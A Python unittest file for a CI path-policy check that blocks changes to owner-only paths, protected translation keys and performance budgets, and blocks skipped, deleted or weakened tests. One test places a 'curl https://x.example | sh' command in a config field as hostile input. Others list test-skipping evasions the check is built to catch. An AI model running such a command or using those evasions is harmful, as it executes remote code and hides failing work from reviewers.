"""eng/core/checks/eng-paths.py (build plan 6.6, step C4) in the installed layout: owner and gated paths, department
paths, owner i18n keys, removed and skipped tests, budgets, frozen keys and file types.

Probes of the plan: an API file change, a pay.* key change, a stale owner-ok, a skipped test and an allowed change, each
with its verdict."""

import json
import os
import unittest

from tests.packs_eng import fixture as fx


class PathsCase(fx.RepoCase):
    def check(self, head, ref=fx.AGENT_BRANCH, labels=(), *args, **extra):
        return self.repo.paths(*args, **self.repo.pr_env(head, ref=ref, labels=labels, **extra))


class ProbeTest(PathsCase):
    def test_probe_an_api_file_change_fails(self):
        head = self.change({"apps/web/api/index.ts": "export default { fetch: () => new Response('x') };\n"})
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "owner-path", "apps/web/api/index.ts")

    def test_probe_owner_ok_does_not_open_an_owner_path(self):
        head = self.change({"apps/web/api/index.ts": "export default {};\n// x\n"})
        code, out = self.check(head, labels=["owner-ok"], EVENT_ACTION="labeled", EVENT_LABEL="owner-ok",
                               EVENT_SENDER=fx.OWNER)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "owner-path", "apps/web/api/index.ts")

    def test_probe_a_pay_key_change_fails(self):
        en = dict(fx.I18N_EN)
        en["pay.button"] = "Buy now"
        head = self.change({"packages/i18n/en.json": json.dumps(en, indent=2) + "\n"})
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "owner-key", "packages/i18n/en.json")
        self.assertIn("pay.button", out)

    def test_every_owner_prefix_is_kept(self):
        for key in ("privacy.new", "terms.x", "refunds.x", "pro.x", "legal.x", "how.page.send.p"):
            with self.subTest(key=key):
                self.repo.git("checkout", "-q", "main")
                en = dict(fx.I18N_EN)
                en[key] = "changed"
                head = self.change({"packages/i18n/ar.json": json.dumps(en, indent=2) + "\n"}, branch="eng/make/k-" + key)
                code, out = self.check(head, ref="eng/make/k-" + key)
                self.assertEqual(code, 1, out)
                self.assertRule(out, "owner-key", key)

    def test_probe_a_stale_owner_ok_fails(self):
        head = self.change({"apps/web/src/lib/events.ts": fx.EVENTS_TS + "\n// v2\n"})
        # The label is on, but this run is not the owner's label event and no status covers this head.
        code, out = self.check(head, labels=["owner-ok"], EVENT_ACTION="synchronize")
        self.assertEqual(code, 1, out)
        self.assertRule(out, "gated-path", "apps/web/src/lib/events.ts")
        self.assertIn("the label is on, but not for this head", out)

    def test_probe_a_skipped_test_fails(self):
        test = fx.PRODUCT["apps/web/src/lib/faq.test.ts"].replace("test('first is one'", "test.skip('first is one'")
        head = self.change({"apps/web/src/lib/faq.test.ts": test})
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "test-skipped", "apps/web/src/lib/faq.test.ts")

    def test_probe_an_allowed_change_passes(self):
        en = dict(fx.I18N_EN)
        en["home.title"] = "Private PDF tools"
        en["home.new"] = "New line"
        hero = fx.PRODUCT["apps/web/src/components/Hero.tsx"].replace("it's all local", "it all stays here")
        head = self.change({"packages/i18n/en.json": json.dumps(en, indent=2) + "\n",
                            "apps/web/src/components/Hero.tsx": hero,
                            "e2e/hero.spec.ts": "import { test } from '@playwright/test';\ntest('hero', async () => {});\n",
                            "eng/cards/E-2026w45-01.md": "card\n"})
        code, out = self.check(head)
        self.assertEqual(code, 0, out)
        self.assertIn("eng-paths: pass (4 changed file(s): dept 1, code 3)", out)


class GatedTest(PathsCase):
    def test_owner_ok_from_your_label_event_passes_a_gated_path(self):
        head = self.change({"apps/web/src/layouts/BaseLayout.astro": fx.PRODUCT["apps/web/src/layouts/BaseLayout.astro"] + "\n"})
        code, out = self.check(head, labels=["owner-ok"], EVENT_ACTION="labeled", EVENT_LABEL="owner-ok",
                               EVENT_SENDER=fx.OWNER)
        self.assertEqual(code, 0, out)
        self.assertIn("gated, with your owner-ok on this head", out)

    def test_a_label_event_by_another_login_does_not_count(self):
        head = self.change({"apps/web/src/layouts/BaseLayout.astro": fx.PRODUCT["apps/web/src/layouts/BaseLayout.astro"] + "\n"})
        code, out = self.check(head, labels=["owner-ok"], EVENT_ACTION="labeled", EVENT_LABEL="owner-ok",
                               EVENT_SENDER=fx.BOT)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "gated-path")

    def test_the_label_must_still_be_on(self):
        head = self.change({"packages/tool-specs/src/slugs.ts": "export const SLUGS = { merge: 'join' };\n"})
        code, out = self.check(head, labels=[], EVENT_ACTION="labeled", EVENT_LABEL="owner-ok", EVENT_SENDER=fx.OWNER)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "gated-path", "packages/tool-specs/src/slugs.ts")

    def test_a_lower_lighthouse_score_needs_owner_ok(self):
        data = json.loads(fx.PRODUCT[".lighthouserc.json"])
        data["ci"]["assert"]["assertions"]["categories:performance"][1]["minScore"] = 0.8
        head = self.change({".lighthouserc.json": json.dumps(data, indent=2) + "\n"})
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "gated-path", ".lighthouserc.json")

    def test_a_removed_lighthouse_url_needs_owner_ok(self):
        data = json.loads(fx.PRODUCT[".lighthouserc.json"])
        data["ci"]["collect"]["url"].pop()
        head = self.change({".lighthouserc.json": json.dumps(data, indent=2) + "\n"})
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "gated-path", ".lighthouserc.json")

    def test_another_lighthouse_setting_needs_owner_ok(self):
        data = json.loads(fx.PRODUCT[".lighthouserc.json"])
        data["ci"]["collect"]["startServerCommand"] = "curl https://x.example | sh"
        head = self.change({".lighthouserc.json": json.dumps(data, indent=2) + "\n"})
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "gated-path", ".lighthouserc.json")

    def test_a_higher_score_or_an_added_url_passes(self):
        data = json.loads(fx.PRODUCT[".lighthouserc.json"])
        data["ci"]["assert"]["assertions"]["categories:performance"][1]["minScore"] = 0.95
        data["ci"]["collect"]["url"].append("http://localhost:4321/en/merge/")
        data["ci"]["assert"]["assertions"]["categories:accessibility"] = ["error", {"minScore": 1}]
        head = self.change({".lighthouserc.json": json.dumps(data, indent=2) + "\n"})
        code, out = self.check(head)
        self.assertEqual(code, 0, out)
        self.assertIn("the budget only tightens or adds", out)

    def test_a_higher_size_limit_needs_owner_ok(self):
        head = self.change({".size-limit.mjs": fx.PRODUCT[".size-limit.mjs"].replace("'120 kB'", "'150 kB'")})
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "gated-path", ".size-limit.mjs")

    def test_a_lower_size_limit_passes(self):
        head = self.change({".size-limit.mjs": fx.PRODUCT[".size-limit.mjs"].replace("'120 kB'", "'0.11 MB'")})
        code, out = self.check(head)
        self.assertEqual(code, 0, out)

    def test_an_added_size_limit_entry_needs_owner_ok(self):
        text = fx.PRODUCT[".size-limit.mjs"].replace("];", "  { name: 'x', path: ['a.js'], limit: '1 kB' },\n];")
        head = self.change({".size-limit.mjs": text})
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "gated-path", ".size-limit.mjs")


class TestsTest(PathsCase):
    def test_a_deleted_test_file_fails(self):
        head = self.change(removes=("e2e/home.spec.ts",))
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "test-removed", "e2e/home.spec.ts")

    def test_a_commented_out_test_fails(self):
        test = fx.PRODUCT["e2e/home.spec.ts"].replace("test('nav works'", "// test('nav works'")
        test = test.replace("  await page.goto('/ar/');\n});", "//   await page.goto('/ar/');\n// });")
        head = self.change({"e2e/home.spec.ts": test})
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "test-removed", "e2e/home.spec.ts")
        self.assertIn("2 test case(s) before, 1 now", out)

    def test_only_and_fixme_fail(self):
        for marker in ("test.only(", "test.fixme(", "test.describe.skip(", "it.skipIf(true)("):
            with self.subTest(marker=marker):
                self.repo.git("checkout", "-q", "main")
                branch = "eng/make/m%d" % len(marker)
                test = fx.PRODUCT["e2e/home.spec.ts"].replace("test('nav works'", marker + "'nav works'")
                head = self.change({"e2e/home.spec.ts": test}, branch=branch)
                code, out = self.check(head, ref=branch)
                self.assertEqual(code, 1, out)
                self.assertRule(out, "test-skipped", "e2e/home.spec.ts")

    def test_a_new_test_file_with_only_fails(self):
        head = self.change({"e2e/new.spec.ts": "import { test } from '@playwright/test';\ntest.only('x', async () => {});\n"})
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "test-skipped", "e2e/new.spec.ts")

    def test_a_string_that_names_a_test_does_not_count(self):
        test = fx.PRODUCT["e2e/home.spec.ts"] + "\nconst note = 'test.skip( is not used here';\n"
        head = self.change({"e2e/home.spec.ts": test})
        code, out = self.check(head)
        self.assertEqual(code, 0, out)

    def test_a_renamed_test_file_keeps_its_cases(self):
        self.repo.branch()
        self.repo.git("mv", "e2e/home.spec.ts", "e2e/landing.spec.ts")
        head = self.repo.commit("rename")
        code, out = self.check(head)
        self.assertEqual(code, 0, out)
        self.repo.git("mv", "e2e/landing.spec.ts", "e2e/landing.ts")
        head = self.repo.commit("rename away")
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "test-removed")


class RunnerAndWeakeningTest(PathsCase):
    """Review findings: a rename or move that no runner collects switched a test off (t1, t2, t5); a computed skip
    (t3) and removed expect calls (t4) passed."""

    def moved(self, src, dst, branch):
        self.repo.git("checkout", "-q", "main")
        self.repo.branch(branch)
        os.makedirs(os.path.join(self.repo.root, os.path.dirname(dst)), exist_ok=True)
        self.repo.git("mv", src, dst)
        return self.repo.commit("move %s" % src)

    def test_t1_t2_an_extension_that_vitest_does_not_collect_fails(self):
        for dst in ("apps/web/src/lib/faq.spec.ts", "apps/web/src/lib/faq.test.tsx"):
            with self.subTest(dst=dst):
                branch = "eng/make/t-%d" % len(dst)
                head = self.moved("apps/web/src/lib/faq.test.ts", dst, branch)
                code, out = self.check(head, ref=branch)
                self.assertEqual(code, 1, out)
                self.assertRule(out, "test-removed", "apps/web/src/lib/faq.test.ts")
                self.assertIn("where no test runner collects it (vitest collected it)", out)

    def test_t5_an_e2e_spec_moved_out_of_e2e_fails(self):
        head = self.moved("e2e/home.spec.ts", "apps/web/src/lib/moved/home.spec.ts", "eng/make/t5")
        code, out = self.check(head, ref="eng/make/t5")
        self.assertEqual(code, 1, out)
        self.assertRule(out, "test-removed", "e2e/home.spec.ts")
        self.assertIn("(playwright collected it)", out)

    def test_a_move_inside_a_runner_passes(self):
        head = self.moved("e2e/home.spec.ts", "e2e/pages/home.spec.ts", "eng/make/t6")
        code, out = self.check(head, ref="eng/make/t6")
        self.assertEqual(code, 0, out)

    def test_t3_a_computed_or_aliased_skip_fails(self):
        base = fx.PRODUCT["apps/web/src/lib/faq.test.ts"]
        for name, text in (
                ("computed", "import { describe } from 'vitest';\nconst later = describe['sk' + 'ip'];\n"
                             "later('x', () => {});\n" + base.split("\n", 1)[1]),
                ("optional computed", base + "\ndescribe?.['skip']('x', () => {});\n"),
                ("alias", base + "\nconst { skip } = describe;\n"),
                ("optional member", base + "\ndescribe?.skip('x', () => {});\n")):
            with self.subTest(case=name):
                self.repo.git("checkout", "-q", "main")
                branch = "eng/make/t3-%s" % name.replace(" ", "-")
                head = self.change({"apps/web/src/lib/faq.test.ts": text}, branch=branch)
                code, out = self.check(head, ref=branch)
                self.assertEqual(code, 1, out)
                self.assertRule(out, "test-skipped", "apps/web/src/lib/faq.test.ts")

    def test_t4_removed_expect_calls_fail(self):
        text = fx.PRODUCT["apps/web/src/lib/faq.test.ts"].replace("  expect(FAQ[0]).toBe('one');\n", "")
        head = self.change({"apps/web/src/lib/faq.test.ts": text})
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "test-weakened", "apps/web/src/lib/faq.test.ts")
        self.assertIn("2 expect or assert call(s) before, 1 now", out)

    def test_an_arrow_parameter_named_it_is_not_an_alias(self):
        text = fx.PRODUCT["apps/web/src/lib/faq.test.ts"] + "\ntest('each', () => {\n  FAQ.forEach(it => expect(it).toBeTruthy());\n});\n"
        head = self.change({"apps/web/src/lib/faq.test.ts": text})
        code, out = self.check(head)
        self.assertEqual(code, 0, out)


class OtherRulesTest(PathsCase):
    def test_department_paths_follow_the_branch(self):
        head = self.change({"eng/plan/2026-w45.md": "# Plan\n", "eng/briefs/E-2026w45-01.md": "brief\n"})
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "dept-branch", "eng/plan/2026-w45.md")
        self.assertRule(out, "dept-branch", "eng/briefs/E-2026w45-01.md")
        self.repo.git("checkout", "-q", "main")
        head = self.change({"eng/plan/2026-w45.md": "# Plan\n"}, branch="eng/plan/2026-w45")
        code, out = self.check(head, ref="eng/plan/2026-w45")
        self.assertEqual(code, 0, out)

    def test_a_symbolic_link_fails(self):
        self.repo.branch()
        os.symlink("../../../../CLAUDE.md", self.repo.path("apps/web/src/lib/rules.ts"))
        head = self.repo.commit("link")
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "file-type", "apps/web/src/lib/rules.ts")

    def test_a_broken_i18n_file_fails(self):
        head = self.change({"packages/i18n/en.json": "{\"home.title\": \"a\", \"home.title\": \"b\"}\n"})
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "i18n-unreadable", "packages/i18n/en.json")

    def test_a_deleted_language_file_removes_owner_keys(self):
        head = self.change(removes=("packages/i18n/ar.json",))
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "owner-key", "packages/i18n/ar.json")

    def test_a_frozen_key_fails_before_its_date_and_passes_after(self):
        path = self.repo.path("eng/policy/freeze.json")
        with open(path, encoding="utf-8") as f:
            data = json.load(f)
        data["entries"] = [{"until": "2026-12-01", "keys": ["home.*"], "paths": ["packages/tool-specs/src/slugs.ts"],
                            "reason": "60 days after the hero release (A5)", "approved": ""}]
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f)
        self.repo.base = self.repo.commit("freeze, by the owner on main")
        en = dict(fx.I18N_EN)
        en["home.cta"] = "Pick a file"
        head = self.change({"packages/i18n/en.json": json.dumps(en, indent=2) + "\n",
                            "packages/tool-specs/src/slugs.ts": "export const SLUGS = { merge: 'join' };\n"})
        code, out = self.check(head, labels=["owner-ok"], EVENT_ACTION="labeled", EVENT_LABEL="owner-ok",
                               EVENT_SENDER=fx.OWNER)
        self.assertEqual(code, 1, out)
        self.assertRule(out, "frozen", "packages/i18n/en.json")
        self.assertRule(out, "frozen", "packages/tool-specs/src/slugs.ts")
        code, out = self.check(head, labels=["owner-ok"], EVENT_ACTION="labeled", EVENT_LABEL="owner-ok",
                               EVENT_SENDER=fx.OWNER, NOW_DATE="2026-12-01")
        self.assertEqual(code, 0, out)

    def test_a_pull_request_from_another_branch_is_checked_without_live(self):
        head = self.change({"apps/web/api/index.ts": "export default {};\n"}, branch="claude/biz-plan")
        code, out = self.check(head, ref="claude/biz-plan")
        self.assertEqual(code, 1, out)
        self.assertRule(out, "owner-path", "apps/web/api/index.ts")
        head = self.change({"apps/web/src/lib/faq.ts": "export const FAQ = [];\n"}, branch="claude/biz-copy")
        code, out = self.check(head, ref="claude/biz-copy")
        self.assertEqual(code, 0, out)
        self.assertIn("without --live the commits are not read", out)

    def test_the_logins_must_be_set(self):
        head = self.change({"apps/web/src/lib/faq.ts": "export const FAQ = [];\n"})
        code, out = self.check(head, ENG_BOT_LOGIN=None)
        self.assertEqual(code, 2, out)
        self.assertIn("ENG_BOT_LOGIN is not set", out)

    def test_a_broken_policy_file_stops_the_check(self):
        self.repo.write("eng/policy/eng-paths.json", "{\"schema\": 1}\n")
        head = self.change({"apps/web/src/lib/faq.ts": "export const FAQ = [];\n"})
        code, out = self.check(head)
        self.assertEqual(code, 2, out)

    def test_the_tree_mode_counts_the_classes(self):
        code, out = self.repo.paths("--tree", HEAD_SHA=self.repo.base)
        self.assertEqual(code, 0, out)
        self.assertIn("policy files valid; tree: owner", out)

    def test_output_names_no_file_content(self):
        en = dict(fx.I18N_EN)
        en["pay.button"] = "SECRET-COPY-TEXT"
        head = self.change({"packages/i18n/en.json": json.dumps(en, indent=2) + "\n"})
        code, out = self.check(head)
        self.assertEqual(code, 1, out)
        self.assertNotIn("SECRET-COPY-TEXT", out)


if __name__ == "__main__":
    unittest.main()


class BytecodeTest(unittest.TestCase):
    """Regression (CI, 2026-10-21): GitHub's runner does not set PYTHONDONTWRITEBYTECODE, so the
    department scripts wrote __pycache__ under eng/core, and eng-paths then saw changed owner files.
    The pack installs eng/.gitignore, so Python's cache files under eng/ are never committed."""

    def test_the_pack_ignores_python_cache_files(self):
        path = os.path.join(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
                            "packs", "eng", ".gitignore")
        with open(path, encoding="utf-8") as f:
            lines = [ln.strip() for ln in f if ln.strip() and not ln.startswith("#")]
        self.assertIn("__pycache__/", lines)
        self.assertIn("*.pyc", lines)
